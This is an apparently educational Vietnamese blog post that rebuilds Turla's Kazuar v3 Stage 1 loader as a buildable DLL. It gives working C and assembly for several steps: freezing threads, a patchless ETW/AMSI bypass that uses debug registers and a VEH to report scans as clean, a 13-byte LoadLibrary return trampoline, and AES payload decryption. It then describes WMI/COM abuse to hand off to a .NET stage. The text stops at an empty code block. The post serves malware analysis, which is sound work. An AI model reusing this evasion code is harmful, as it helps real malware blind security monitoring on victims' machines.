---
layout: blog
title: "Kazuar v3 Evasion Technique"
description: "Phân tích toàn bộ Stage 1 của Turla Kazuar v3 Loader theo bài viết trên r136a1.dev và cấu trúc repo cài đặt: từ Thread Suspension, Patchless ETW/AMSI, LoadLibrary Control Flow Redirection đến chuỗi WMI, ADODB.Stream, ShellWindows và COM Surrogate handoff."
date: 2026-12-20
author: Kaiversus
difficulty: Intermediate
---

## Overview

Trong bài phân tích [COMmand & Evade: Turla's Kazuar v3 Loader](https://r136a1.dev/2026/01/14/command-and-evade-turlas-kazuar-v3-loader/) trên `r136a1.dev`, Dominik Reichel (Unit 42) đã chỉ ra một điểm rất đặc trưng của Kazuar v3: thay vì tự mình thực hiện các thao tác nhạy cảm trên Registry, Filesystem hay tạo `thread` mới, **Stage 1 (**`hpbprndiLOC.dll`**)** tận dụng tối đa cơ chế **Windows Loader** và **Component Object Model (COM)** để vừa vô hiệu hóa [[telemetry::dữ liệu giám sát hệ thống được ghi nhận bởi OS hoặc EDR]], vừa đẩy quyền thực thi hành vi sang các process hệ thống hợp pháp như `wmiprvse.exe`, `explorer.exe`, và `dllhost.exe`.

Repo này cài đặt trọn vẹn luồng Stage 1 của Kazuar v3 trong một DLL duy nhất (`build/hpbprndiLOC.dll`), kết hợp 3 [[POC::Proof of Concept, mã nguồn mẫu chứng minh tính khả thi của một kỹ thuật]] của tác giả (`PatchlessEtwAndAmsiBypass`, `LoadLibraryControlFlowRedirection`, `ShellWindowComFolderCreate`) cùng toàn bộ chuỗi thao tác COM/WMI/Crypto của Stage 1. Trong đó, 5 kỹ thuật evasion có thể bật/tắt độc lập qua `build.py`, còn 4 thao tác lõi của Stage 1 (`decrypt_payload`, `wmi_registry`, `adodb_stream`, `com_activate`) luôn được bật để chạy xuyên suốt từ lúc DLL được nạp đến điểm chuyển giao sang Stage 2.

<img src="/assets/images/blogs/kazuar/ref_file_execution_chain.png" alt="Kazuar v3 Overall File Execution Chain (r136a1.dev)" style="width: 100%;">

### Execution Context: Sideloading Chain & DllMain Loader Lock

Theo bài phân tích gốc, chuỗi lây nhiễm bắt đầu từ VBScript `8RWRLT.vbs` tải về `hpbprndi.exe` (một binary hợp pháp của HP dùng làm host process) cùng `hpbprndiLOC.dll` ([[MFC Satellite DLL::DLL chứa tài nguyên ngôn ngữ/giao diện của ứng dụng MFC, được nạp động qua LoadLibrary khi khởi chạy]] bị sideload) và các file payload mã hóa. Khi `hpbprndi.exe` gọi `LoadLibraryA("hpbprndiLOC.dll")`, Windows Loader gọi vào `DllMain(DLL_PROCESS_ATTACH)` trong khi đang giữ [[Loader Lock::critical section nội bộ (LdrpLoaderLock) của Windows dùng để đồng bộ hóa việc nạp/gỡ module trong một process]]. Hiểu đơn giản, `Loader Lock` là khóa độc quyền của Windows PE Loader dùng để bảo vệ danh sách module trong bộ nhớ không bị hai `thread` sửa đổi cùng lúc. Trong thời gian khóa này còn hiệu lực (tức toàn bộ thời gian `DllMain` đang chạy), bất kỳ lời gọi nào lại cần xin `Loader Lock` (như nạp thêm DLL, khởi tạo `COM` qua `CoCreateInstance`, tạo `thread` mới và chờ nó chạy) đều sẽ bị chặn đứng và gây ra [[deadlock::tình trạng hai hay nhiều thread chờ đợi lẫn nhau vô thời hạn]] hoặc [[race condition::lỗi tranh chấp xảy ra khi nhiều thread truy cập hoặc sửa đổi cùng một vùng dữ liệu không đồng bộ]].

Trong mẫu thật của Kazuar v3, `DllMain` điều phối 4 hàm export (`Fxmbrfqx`, `Qtupnngh`, `Iotnj`, `Waoqmz`) thông qua các [[callback API::các hàm Win32 nhận con trỏ hàm từ người gọi để hệ điều hành tự động gọi ngược lại khi duyệt tài nguyên]] lồng nhau (`EnumWindows`, `EnumSystemCodePagesW`, `EnumResourceTypesW`, `EnumDesktopsW`) để làm rối luồng thực thi.

<img src="/assets/images/blogs/kazuar/ref_native_loader_control_flow.png" alt="Native Loader Control Flow: DllMain to Exported Functions (r136a1.dev)" style="width: 75%;"><img src="/assets/images/blogs/kazuar/img_01.png" alt="Kazuar v3 Stage 1 Simulation: DllMain Execution Flow" style="width: 100%;">

Để xử lý ràng buộc này, `src/dllmain.c` tách quá trình thực thi thành hai pha nối tiếp nhau một cách tự nhiên. Ở **Pha 1 (khi vẫn còn nằm trong** `DllMain` **và đang giữ** `Loader Lock`**)**, loader chỉ làm những việc nhẹ nhàng và tối quan trọng để dọn đường: tạm dừng các `thread` khác nhằm tránh xung đột bộ nhớ, cài đặt cơ chế chặn ETW/AMSI qua `hardware breakpoint`, và gắn một đoạn chuyển hướng tạm thời ngay tại `return address` của `LoadLibrary`. Sau khi hoàn tất, `DllMain` đánh thức các `thread` khác rồi trả về `TRUE` như một DLL hoàn toàn bình thường. Ngay khoảnh khắc `LoadLibrary` nhả `Loader Lock` và chuẩn bị quay về `hpbprndi.exe`, **Pha 2** mới thực sự bắt đầu: luồng CPU bị bẻ hướng sang `target.asm`, lập tức gỡ bỏ đoạn chuyển hướng để xóa dấu vết, rồi mới gọi `ExecuteStage1Payload()` thực thi toàn bộ chuỗi giải mã và COM Abuse ở trạng thái tự do.

---

## Stage 1 Repository Architecture

Bảng dưới đây đối chiếu trực tiếp giữa các hàm/giai đoạn trong bài phân tích gốc trên `r136a1.dev` với từng file nguồn trong repo:

| Nhóm | Thành phần gốc (Blog `r136a1.dev`) | File trong repo | Vai trò chính |
| --- | --- | --- | --- |
| **Builder** | Toolchain cấu hình mẫu | `build.py` | Sinh `src/config.h` (`CORE_FEATURES` luôn bật + `EVASION_FEATURES` theo CLI) và compile 10 file C + `target.asm` thành `hpbprndiLOC.dll`. |
| **Orchestrator** | `DllMain` | `src/dllmain.c` | Điều phối Step 0..3 trong `DllMain` và hàm `ExecuteStage1Payload()` (Step A..F) sau khi thoát `Loader Lock`. |
| **Evasion (Toggle)** | `Fxmbrfqx` (Thread Freeze) | `src/thread_suspend.c` | Chụp snapshot và đóng băng mọi `thread` khác cùng `PID` để tránh `race condition` khi sửa `DrX` và ghi hook. |
| **Evasion (Toggle)** | `Qtupnngh` run 2 (HW BP) | `src/evasion_etw_amsi.c` | POC #1: `VEH` + `Dr0`/`Dr1`/`Dr7` + `NtContinue` chặn `NtTraceControl` (ETW) và `AmsiScanBuffer` (AMSI). |
| **Evasion (Toggle)** | `Qtupnngh` run 1 + `Iotnj` + `Waoqmz` | `src/control_flow.c` & `src/target.asm` | POC #2: `StackWalk64` tìm `return address` của `LoadLibrary*`, ghi `trampoline` 13 bytes và tự gỡ khi kích hoạt. |
| **Core + Toggle** | Shell COM Folder Creation | `src/com_folder.c` | POC #3: Dùng `CLSID_ShellWindows` nhờ `explorer.exe` tạo thư mục `C:\ProgramData\WindowsSupport\Packages\Drivers`. |
| **Core (Always)** | Stage 2 Assembly Decryption | `src/decrypt_payload.c` | Dùng Windows CNG (`bcrypt.h`) giải mã AES-256-CBC với Key = `SHA256(seed)` và IV = `MD5(seed)`. |
| **Core (Always)** | WMI `StdRegProv` (64-bit) | `src/wmi_registry.c` | Nhờ `wmiprvse.exe` sao chép `ADODB.Stream` vào `HKCU` và đăng ký 3 COM `CLSID` trỏ tới `mscoree.dll`. |
| **Core (Always)** | `ADODB.Stream` File Write | `src/adodb_stream.c` | Ghi payload `jtjdypzmb.yqg` xuống đĩa qua COM `ADODB.Stream` thay vì gọi `CreateFileW`/`WriteFile`. |
| **Core (Always)** | COM Surrogate Handoff | `src/com_activate.c` | Gọi `CoCreateInstance` kích hoạt 3 `CLSID` để `mscoree.dll` nạp CLR vào `dllhost.exe` (điểm chuyển giao Stage 2). |

---

## Author's POCs Overview

Trước khi đi vào từng bước thực thi của Stage 1, cần nắm rõ 3 [[POC::Proof of Concept, mã nguồn mẫu chứng minh tính khả thi của một kỹ thuật]] do tác giả bài phân tích (TheEnergyStory / Dominik Reichel) công bố riêng lẻ để tái hiện các kỹ thuật cốt lõi của Kazuar v3:

1. **`PatchlessEtwAndAmsiBypass`** ([GitHub](https://github.com/TheEnergyStory/PatchlessEtwAndAmsiBypass)): Giải quyết bài toán vô hiệu hóa [[ETW::Event Tracing for Windows, hệ thống ghi nhật ký sự kiện nhân và user-mode của Windows]] và [[AMSI::Antimalware Scan Interface, giao diện chuẩn cho phép ứng dụng gửi buffer/script cho phần mềm bảo mật quét]] mà không ghi đè byte nào lên bộ nhớ `.text` của `ntdll.dll` hay `amsi.dll`. POC này dùng `Hardware Breakpoint` (`Dr0`/`Dr1`/`Dr7`) kết hợp `Vectored Exception Handler (VEH)` và `NtContinue` để chặn đứng `NtTraceControl` cùng `AmsiScanBuffer` ở tầng CPU (tương ứng **Step 2**).
2. **`LoadLibraryControlFlowRedirection`** ([GitHub](https://github.com/TheEnergyStory/LoadLibraryControlFlowRedirection)): Giải quyết bài toán thoát khỏi `Loader Lock` của `DllMain` mà không cần gọi `CreateThread` hay `QueueUserAPC`. POC này dùng `StackWalk64` lần ngược call stack để tìm `return address` của `LoadLibrary*`, gắn tạm một đoạn `trampoline` 13 bytes để chuyển hướng luồng chạy sau khi `LoadLibrary` nhả `Loader Lock`, rồi gỡ bỏ hook ngay lập tức (tương ứng **Step 3**).
3. **`ShellWindowComFolderCreate`** ([GitHub](https://github.com/TheEnergyStory/ShellWindowComFolderCreate)): Giải quyết bài toán [[process attribution::việc hệ điều hành/EDR gắn nhãn nguồn gốc hành động cho một process cụ thể]] khi tạo thư mục staging trên đĩa. Thay vì để `hpbprndi.exe` gọi `CreateDirectoryW`, POC này đi qua chuỗi `IDispatch` của `CLSID_ShellWindows` để yêu cầu `explorer.exe` tự tạo thư mục thông qua `LRPC` (tương ứng **Step 6**).

---

## Stage 1 Mechanisms (10-Step Flow)

Tổng hợp từ chuỗi sideloading đến khi chuyển giao sang Stage 2, toàn bộ Stage 1 vận hành theo đúng trình tự 10 bước sau:

| Step | Tên bước | Process thực thi | Mục tiêu chính |
| :--- | :--- | :--- | :--- |
| **1** | **Suspend threads** | `hpbprndi.exe` | Đóng băng toàn bộ `thread` khác để tránh `race condition`. |
| **2** | **ETW/AMSI bypass** | Trong `process` | Tắt logging ETW và scanning AMSI bằng `Dr0`/`Dr1` + `VEH`. |
| **3** | **Control Flow Redirection** | Trong `process` | Hook `LoadLibrary` return address để thoát khỏi `Loader Lock`. |
| **4** | **Decrypt payload** | Trong `process` | Giải mã `.NET` assembly (`jtjdypzmb.yqg`) trong memory bằng AES-256-CBC. |
| **5** | **WMI Registry** | `wmiprvse.exe` | Sao chép đăng ký `ADODB.Stream` vào `HKCU` bằng `StdRegProv`. |
| **6** | **Shell COM Folder** | `explorer.exe` | Tạo thư mục `C:\ProgramData\WindowsSupport\Packages\Drivers`. |
| **7** | **ADODB.Stream** | Trong `process` | Ghi file `.NET` assembly xuống đĩa qua COM thay cho `CreateFileW`. |
| **8** | **WMI Registry (lần 2)** | `wmiprvse.exe` | Đăng ký 3 COM `CLSID` trỏ tới `mscoree.dll` và `jtjdypzmb.yqg`. |
| **9** | **CoCreateInstance** | `dllhost.exe` | Kích hoạt COM surrogate nạp CLR chạy Stage 2. |
| **10** | **Resume threads** | `hpbprndi.exe` | Mở đóng băng các `thread` còn lại, `hpbprndi.exe` tiếp tục bình thường. |

### Step 1: Suspend Threads (`Fxmbrfqx` -> `src/thread_suspend.c`)

Trong một `process` Windows, hiếm khi chỉ có một `thread` chạy đơn lẻ; các thư viện hệ thống hoặc agent giám sát có thể chạy song song trên những `thread` khác trong cùng `address space`. Nếu loader đang sửa thanh ghi debug hoặc ghi đè 13 bytes `trampoline` lên vùng nhớ thực thi mà một `thread` khác vô tình chạy ngang qua đúng địa chỉ đó, `process` sẽ lập tức crash vì `ACCESS_VIOLATION`. Đó là lý do trong mẫu gốc, hàm `Fxmbrfqx` đóng băng toàn bộ `thread` khác trước khi làm bất kỳ thao tác nhạy cảm nào.

Trong `src/thread_suspend.c`, hàm `SuspendOtherThreads()` giải quyết việc này bằng cách chụp một snapshot toàn hệ thống thông qua `CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0)`. Vì Windows không có API chụp snapshot thread riêng cho một `process`, code phải duyệt qua danh sách `THREADENTRY32` và tự lọc những `thread` có cùng `PID` với mình nhưng khác `TID` hiện tại. Với mỗi `thread` tìm được, code xin quyền `THREAD_SUSPEND_RESUME` qua `OpenThread`, gọi `SuspendThread()` để tạm dừng nó lại, và cất `handle` vào mảng `g_SuspendedThreads[256]`. Đến cuối `DllMain`, khi mọi cài đặt đã an toàn, `ResumeOtherThreads()` sẽ duyệt ngược mảng này để đánh thức tất cả trở lại.

```c
// src/thread_suspend.c: Đóng băng các thread khác cùng process để tránh race condition
if (te.th32OwnerProcessID == dwPid && te.th32ThreadID != dwTid) {
    HANDLE hThread = OpenThread(THREAD_SUSPEND_RESUME, FALSE, te.th32ThreadID);
    if (hThread) {
        if (SuspendThread(hThread) != (DWORD)-1) {
            g_SuspendedThreads[g_SuspendedCount++] = hThread;
        } else {
            CloseHandle(hThread);
        }
    }
}
```

**Code Breakdown (`src/thread_suspend.c`):**
* **Block 1 (Snapshot & Filter `PID`/`TID`)**: `CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0)` buộc phải truyền `0` vì Windows không lọc thread theo `PID` lúc tạo snapshot. Vòng lặp kiểm tra `te.th32OwnerProcessID == dwPid` để giữ lại các `thread` thuộc `hpbprndi.exe` và `te.th32ThreadID != dwTid` để tránh tự đóng băng chính `thread` đang chạy `DllMain`.
* **Block 2 (Save `handle` & Restore)**: Mỗi `thread` được mở với quyền `THREAD_SUSPEND_RESUME` rồi `SuspendThread()`. Các `handle` hợp lệ được lưu vào mảng `g_SuspendedThreads` để `ResumeOtherThreads()` gọi `ResumeThread()` ở cuối `DllMain`.

### Step 2: Patchless ETW & AMSI Bypass (`src/evasion_etw_amsi.c`)

Tại sao Kazuar v3 lại cần vô hiệu hóa ETW và AMSI ngay ở Stage 1? Bởi vì ở các bước sau, Stage 1 sẽ thao tác liên tục với WMI, `ADODB.Stream`, và cuối cùng là nạp một `.NET Assembly` (`jtjdypzmb.yqg`) vào CLR. Cả CLR (từ .NET 4.8 trở đi) lẫn nhiều sensor của EDR đều gửi sự kiện qua [[ETW::Event Tracing for Windows, hệ thống ghi nhật ký sự kiện nhân và user-mode của Windows]] và gửi buffer assembly qua [[AMSI::Antimalware Scan Interface, giao diện chuẩn cho phép ứng dụng gửi buffer/script cho phần mềm bảo mật quét]].

<img src="/assets/images/blogs/kazuar/img_02.png" alt="Patchless ETW &amp; AMSI Bypass via Hardware Breakpoints" style="width: 100%;">

Cách truyền thống để vô hiệu hóa ETW và AMSI là mở quyền ghi lên vùng nhớ `.text` của `ntdll.dll` và `amsi.dll`, rồi chép đè lệnh `RET` (`0xC3`) vào đầu hàm `NtTraceControl` hoặc `AmsiScanBuffer`. Nhược điểm lớn của cách này là làm thay đổi mã máy gốc trên RAM, rất dễ bị các cơ chế kiểm tra toàn vẹn bộ nhớ phát hiện. Thay vào đó, `SetupPatchlessBypass()` cài đặt một cơ chế "không cần sửa code" (**patchless**) bằng cách tận dụng chính tính năng debug tích hợp sẵn trong phần cứng CPU x64 kết hợp với [[VEH::Vectored Exception Handler, cơ chế xử lý ngoại lệ cấp process chạy trước SEH]].

Cơ chế **Hardware Breakpoint** hoạt động ở tầng phần cứng CPU x64 thông qua các thanh ghi debug (`Dr0`..`Dr3` lưu địa chỉ mục tiêu, `Dr7` bật/tắt điều kiện kích hoạt). Đầu tiên, code gọi `AddVectoredExceptionHandler(1, VehHandler)` để đăng ký `VehHandler` làm trình xử lý ngoại lệ ưu tiên số 1, chạy trước mọi [[SEH::Structured Exception Handler, cơ chế xử lý ngoại lệ gắn theo từng thread/stack frame]] thông thường. Tiếp theo, sau khi lấy địa chỉ hai hàm mục tiêu, code gọi `GetThreadContext` với cờ `CONTEXT_DEBUG_REGISTERS` để đọc bộ thanh ghi debug của `thread` hiện tại, ghi địa chỉ `NtTraceControl` vào `Dr0` (kích hoạt bằng bit `0x1` trên `Dr7`) và `AmsiScanBuffer` vào `Dr1` (kích hoạt bằng bit `0x4` trên `Dr7`). Thay vì gọi `SetThreadContext` (một API user-mode thường bị EDR theo dõi chặt), loader gọi thẳng native API `NtContinue(&ctx, FALSE)` để CPU nạp ngay trạng thái thanh ghi mới.

Ngay khi bất kỳ đoạn code nào trong `process` gọi tới `NtTraceControl` hoặc `AmsiScanBuffer`, phần cứng CPU phát hiện `RIP` chạm đúng địa chỉ trong `Dr0`/`Dr1` và lập tức phát sinh ngoại lệ `EXCEPTION_SINGLE_STEP`, chuyển quyền điều khiển về `VehHandler` trước khi lệnh đầu tiên của hàm kịp thực thi. Tại đây, `VehHandler` chỉ việc giả lập một lệnh `RET` ngay trên cấu trúc `CONTEXT`: đọc `return address` nằm ở đỉnh [[stack::vùng nhớ ngăn xếp lưu trữ return address và tham số truyền vào hàm]] gán thẳng vào `ctx->Rip` và cộng `ctx->Rsp += 8`. Riêng với `AmsiScanBuffer`, theo quy ước `x64 fastcall`, 4 tham số đầu nằm trong `RCX`, `RDX`, `R8`, `R9`, tham số thứ 5 nằm ở `[RSP + 40]`, nên con trỏ kết quả `AMSI_RESULT* pResult` (tham số thứ 6) nằm ở `[RSP + 48]` (sau `8` bytes return address + `32` bytes [[shadow space::vùng 32 bytes trống trên stack mà caller phải cấp phát trước khi gọi hàm theo quy ước x64 fastcall]] + `8` bytes arg5). `VehHandler` ghi `*pResult = 0` (`AMSI_RESULT_CLEAN`) và đặt `ctx->Rax = S_OK`, khiến hàm gọi tin rằng quá trình quét đã diễn ra thành công và dữ liệu hoàn toàn sạch.

<img src="/assets/images/blogs/kazuar/img_06.png" alt="x64 Stack &amp; Debug Registers: Patchless ETW/AMSI Spoofing" style="width: 100%;">

```c
// src/evasion_etw_amsi.c: VehHandler xử lý ngoại lệ EXCEPTION_SINGLE_STEP từ Dr0/Dr1
static ULONG VehHandler(PEXCEPTION_POINTERS pExInfo) {
    if (pExInfo->ExceptionRecord->ExceptionCode != EXCEPTION_SINGLE_STEP)
        return EXCEPTION_CONTINUE_SEARCH;

    PVOID addr = pExInfo->ExceptionRecord->ExceptionAddress;
    PCONTEXT ctx = pExInfo->ContextRecord;

    if (addr == g_pNtTraceControl) {
        // ETW: Pop return address từ đỉnh stack rồi nhảy thẳng về caller
        ctx->Rip = *(ULONG_PTR*)ctx->Rsp;
        ctx->Rsp += 8;
        return EXCEPTION_CONTINUE_EXECUTION;
    }

    if (addr == g_pAmsiScanBuffer) {
        // AMSI: Tham số thứ 6 (AMSI_RESULT* pResult) nằm tại [RSP + 48] trên x64
        PULONG pResult = *(PULONG*)(ctx->Rsp + 48);
        *pResult = 0; // AMSI_RESULT_CLEAN
        ctx->Rip = *(ULONG_PTR*)ctx->Rsp;
        ctx->Rsp += 8;
        ctx->Rax = S_OK;
        return EXCEPTION_CONTINUE_EXECUTION;
    }
    return EXCEPTION_CONTINUE_SEARCH;
}

// Thiết lập Dr0/Dr1/Dr7 và nạp ngay vào CPU bằng NtContinue
AddVectoredExceptionHandler(1, (PVECTORED_EXCEPTION_HANDLER)VehHandler);
CONTEXT ctx = { .ContextFlags = CONTEXT_DEBUG_REGISTERS };
GetThreadContext(GetCurrentThread(), &ctx);

ctx.Dr0 = (ULONG_PTR)g_pNtTraceControl;  ctx.Dr7 |= 0x1; // Local enable Dr0
ctx.Dr1 = (ULONG_PTR)g_pAmsiScanBuffer; ctx.Dr7 |= 0x4; // Local enable Dr1

PFN_NtContinue pfnNtContinue = (PFN_NtContinue)GetProcAddress(hNtDll, "NtContinue");
pfnNtContinue(&ctx, FALSE); // Áp dụng CONTEXT ngay lập tức không qua SetThreadContext
```

**Code Flow Summary (`src/evasion_etw_amsi.c`):** (1) Đăng ký `VehHandler` và nạp `Dr0`/`Dr1`/`Dr7` qua `NtContinue` -> (2) Khi CPU chạm `Dr0`/`Dr1`, `VehHandler` bắt `EXCEPTION_SINGLE_STEP` và giả lập `RET` sạch.

* **Block 1 (Setup `CONTEXT` & Enable `Dr0`/`Dr1`)**: `AddVectoredExceptionHandler(1, ...)` đặt `VehHandler` lên đầu chuỗi ngoại lệ. Trên thanh ghi `Dr7`, bit `0x1` bật local breakpoint cho `Dr0` (`NtTraceControl`) và bit `0x4` bật local breakpoint cho `Dr1` (`AmsiScanBuffer`). Hàm `NtContinue(&ctx, FALSE)` ghi thẳng `CONTEXT` mới vào CPU mà không đi qua `SetThreadContext`.
* **Block 2 (Emulate `RET` inside `VehHandler`)**: Với cả hai hàm, cặp lệnh `ctx->Rip = *(ULONG_PTR*)ctx->Rsp; ctx->Rsp += 8;` thực hiện đúng thao tác của lệnh `RET` (đọc `return address` ở đỉnh `stack` gán vào `RIP`, rồi pop 8 bytes khỏi `RSP`). Riêng `AmsiScanBuffer` cần thêm bước ghi `*pResult = 0` (`AMSI_RESULT_CLEAN`) tại `ctx->Rsp + 48` (vì trên x64 `8B ret + 32B shadow space + 8B arg5 = 48`) và đặt `ctx->Rax = S_OK`.

### Step 3: LoadLibrary Control Flow Redirection (`Qtupnngh` -> `src/control_flow.c` + `src/target.asm`)

Trong bài gốc, `Qtupnngh` được gọi hai lần: lần 1 (cùng `Iotnj` và `Waoqmz`) để cài đặt chuyển hướng, và lần 2 để thực thi payload sau khi `LoadLibraryA` thoát khỏi `Loader Lock`. Repo cài đặt cơ chế này thông qua sự phối hợp giữa `src/control_flow.c` và `src/target.asm`.

<img src="/assets/images/blogs/kazuar/img_03.png" alt="LoadLibrary Control Flow Redirection (control_flow.c + target.asm)" style="width: 100%;">

Bài toán khó nhất của Stage 1 là: làm sao chạy toàn bộ payload **sau khi** `DllMain` **đã thoát** (tức `Loader Lock` đã được giải phóng) mà **không phải gọi** `CreateThread` **hay** `QueueUserAPC` (vốn dễ gây chú ý cho EDR)? Trong mẫu gốc, hàm `Qtupnngh` được gọi hai lần cùng `Iotnj` và `Waoqmz` để giải quyết bài toán này bằng cách mượn chính đường quay về của `LoadLibrary()`.

Ở **Pha A (bên trong** `DllMain`**)**, loader chuẩn bị một cú bẻ lái ngay trên `call stack`. Trước tiên, `DllMain` gọi `TargetFunction()` trong `src/target.asm` lần thứ nhất. Vì các biến toàn cục `g_lpSavedBytes` và `g_pReturnLoadLibrary` lúc này đều đang bằng `0`, hàm đi vào nhánh `get_near_target_address` và dùng cặp lệnh `call next_instr; pop rax` để tự đọc chính xác địa chỉ hiện tại của mình trong section `.text` lưu vào `g_pNearTargetAddress`. Dựa vào mốc đó, `SearchTargetAddress()` quét 32 bytes kế tiếp để tìm cặp [[opcode::mã máy nhị phân tương ứng với từng lệnh CPU]] `0x50 0x56` (`PUSH RAX; PUSH RSI`), chính là [[prologue::đoạn lệnh mở đầu của một hàm dùng để lưu trữ thanh ghi và thiết lập stack frame]] đánh dấu điểm bắt đầu của nhãn `target_address`. Song song đó, `GetLoadLibraryReturnAddress()` dùng `RtlCaptureContext` và `StackWalk64` lần ngược từng `stack frame` từ `DllMain` lên tới `LoadLibraryA`/`W`/`ExA`/`ExW` để tìm ra `sf.AddrReturn.Offset`, tức địa chỉ lệnh kế tiếp trong `hpbprndi.exe` mà `LoadLibrary` sẽ quay về. Sau khi sao lưu 13 bytes gốc tại địa chỉ này vào heap, `HookAtAddress()` mở quyền `PAGE_EXECUTE_READWRITE` và ghi đè một đoạn `trampoline` 13 bytes (`MOV R10, target_address; CALL R10`).

Đến **Pha B (sau khi** `DllMain` **trả về** `TRUE`**)**, Windows Loader hoàn tất việc nạp DLL, nhả `Loader Lock`, và thực hiện lệnh `RET` cuối cùng của `LoadLibrary()`. Thay vì tiếp tục chạy bình thường trong `hpbprndi.exe`, CPU chạy trúng 13 bytes `trampoline` và nhảy thẳng vào `target_address` trong `target.asm`. Việc đầu tiên mà `target_address` làm là gọi `UnhookAtAddress()` để ghi trả 13 bytes gốc, đảm bảo đoạn hook chỉ tồn tại đúng một tích tắc rồi biến mất khỏi RAM. Ngay sau đó, nó gọi `MainRedirectTargetFunction()` để chạy toàn bộ `ExecuteStage1Payload()` bên ngoài `Loader Lock`, rồi mới khôi phục các thanh ghi và ghi `g_pReturnLoadLibrary` đè lên `[rsp+8h]` để `ret` về đúng lệnh gốc của `hpbprndi.exe` như chưa từng có chuyện gì xảy ra.

<img src="/assets/images/blogs/kazuar/img_07.png" alt="Memory &amp; Stack Layout: 13-Byte Trampoline &amp; Clean Return" style="width: 100%;">

```c
// src/control_flow.c: Stack walk tìm return address của LoadLibrary* và ghi 13B trampoline
while (TRUE) {
    BOOL ok = StackWalk64(IMAGE_FILE_MACHINE_AMD64, hProcess, hThread, &sf, &context,
                          NULL, (void*)funcs.pSymFunctionTableAccess64,
                          (void*)funcs.pSymGetModuleBase64, NULL);
    if (sf.AddrPC.Offset == 0) break;

    if (SymFromAddr(hProcess, sf.AddrPC.Offset, &disp, pSym)) {
        // Khớp LoadLibraryA / LoadLibraryW / LoadLibraryExA / LoadLibraryExW
        if (strcmp(pSym->Name, szLoadLibraries[i]) == 0) {
            result = sf.AddrReturn.Offset; // Địa chỉ lệnh kế tiếp trong caller
            break;
        }
    }
}

// Ghi 13 bytes trampoline tại g_pReturnLoadLibrary: MOV R10, target; CALL R10
VirtualProtect(lpPatch, 13, PAGE_EXECUTE_READWRITE, &dwOld);
*(WORD*)((UINT_PTR)lpPatch) = 0xBA49;                      // MOV R10, imm64
*(UINT_PTR*)((UINT_PTR)lpPatch + 2) = (UINT_PTR)g_pTargetAddress;
*(BYTE*)((UINT_PTR)lpPatch + 10) = 0x41;                   // CALL R10
*(BYTE*)((UINT_PTR)lpPatch + 11) = 0xFF;
*(BYTE*)((UINT_PTR)lpPatch + 12) = 0xD2;
VirtualProtect(lpPatch, 13, dwOld, &dwDummy);
```

```asm
; src/target.asm: Hai pha thực thi trong TargetFunction
TargetFunction PROC
    cmp qword ptr [g_lpSavedBytes], 0
    jz get_near_target_address
    cmp qword ptr [g_pReturnLoadLibrary], 0
    jz get_near_target_address
    jmp target_address

get_near_target_address:
    call next_instr
next_instr:
    pop rax                        ; Lấy địa chỉ hiện tại trong .text làm mốc tìm 0x50 0x56
    mov [g_pNearTargetAddress], rax
    ret

target_address:
    push rax                       ; Opcode 0x50 (SearchTargetAddress quét tìm cặp byte này)
    push rsi                       ; Opcode 0x56
    sub rsp, 28h
    mov [rsp+20h], r8
    mov [rsp+28h], r9

    mov rcx, [g_lpSavedBytes]      ; Gỡ ngay 13 bytes trampoline để không để lại hook trên RAM
    mov rdx, [g_pReturnLoadLibrary]
    mov r8d, 0Dh
    call UnhookAtAddress

    call MainRedirectTargetFunction ; Chạy ExecuteStage1Payload() bên ngoài Loader Lock
    ...
    mov rax, [g_pReturnLoadLibrary] ; Ghi đè return address trên stack để quay về đúng caller
    mov [rsp+8h], rax
    pop rax
    ret
TargetFunction ENDP
```

**Code Flow Summary (`src/control_flow.c` + `src/target.asm`):** (1) Tự định vị nhãn `target_address` trong `.text` -> (2) `StackWalk64` tìm `return address` của `LoadLibrary*` và ghi 13-byte `trampoline` -> (3) Khi `LoadLibrary` `RET`, `target.asm` tự gỡ hook, chạy Stage 1, rồi trả về đúng caller.

* **Block 1 (Locate `target_address` under ASLR)**: Ở lần gọi đầu từ `DllMain`, `g_lpSavedBytes == 0` nên `TargetFunction` rẽ sang `get_near_target_address`. Cặp lệnh `call next_instr; pop rax` đọc địa chỉ runtime trong `.text` lưu vào `g_pNearTargetAddress`, làm mốc để `SearchTargetAddress()` quét tìm signature `0x50 0x56` (`PUSH RAX; PUSH RSI`) của `target_address`.
* **Block 2 (Stack Walk & Write 13-byte `trampoline`)**: `StackWalk64` kết hợp `SymFromAddr` duyệt ngược call stack cho đến khi gặp `LoadLibraryA/W/ExA/ExW` và lấy `sf.AddrReturn.Offset`. `HookAtAddress` mở quyền `PAGE_EXECUTE_READWRITE` rồi ghi `0x49 0xBA <8B addr> 0x41 0xFF 0xD2` (`MOV R10, imm64; CALL R10`), dùng thanh ghi tạm `R10` để không ghi đè tham số hàm.
* **Block 3 (Unhook & Return to Caller in `target.asm`)**: Khi `LoadLibrary` `RET` vào `target_address`, code gọi ngay `UnhookAtAddress` hoàn trả 13 bytes gốc, chạy `MainRedirectTargetFunction()`, rồi ghi `g_pReturnLoadLibrary` vào `[rsp+8h]` trước khi `POP RAX; RET` để `hpbprndi.exe` chạy tiếp bình thường.

---

### Step 4: Decrypt Payload in Memory (`src/decrypt_payload.c`)

Trong thực tế, `hpbprndiLOC.dll` đọc file payload mã hóa đi kèm trong thư mục sideloading và giải mã Stage 2 (`.NET COM assembly` tên `jtjdypzmb.yqg`) ngay trên memory. Trong `src/decrypt_payload.c`, `DecryptPayloadFile()` tìm file `encrypted_payload.bin` cùng thư mục với executable, dùng **[[Windows CNG::Cryptography API Next Generation, bộ API mật mã chuẩn của Windows (bcrypt.dll) thay thế CryptoAPI cũ]] (**`bcrypt.h`**)** (có sẵn trên Windows, không cần thư viện ngoài như OpenSSL) để suy xuất khóa từ seed `"2337973361"`:

- **AES Key (32 bytes)**: `SHA-256("2337973361")` qua `BCryptOpenAlgorithmProvider(BCRYPT_SHA256_ALGORITHM)`.
    
- **IV (16 bytes)**: `MD5("2337973361")` qua `BCryptOpenAlgorithmProvider(BCRYPT_MD5_ALGORITHM)`.
    
- Sau đó gọi `BCryptDecrypt` với thuật toán `AES-256-CBC` (`BCRYPT_CHAIN_MODE_CBC`, `BCRYPT_BLOCK_PADDING`) để thu được plaintext trên heap (nếu không có file `encrypted_payload.bin`, code ghi một chuỗi marker thay thế để các bước COM phía sau vẫn chạy thông suốt).
    

```c
// src/decrypt_payload.c: Suy xuất Key = SHA256(seed), IV = MD5(seed) và giải mã AES-256-CBC
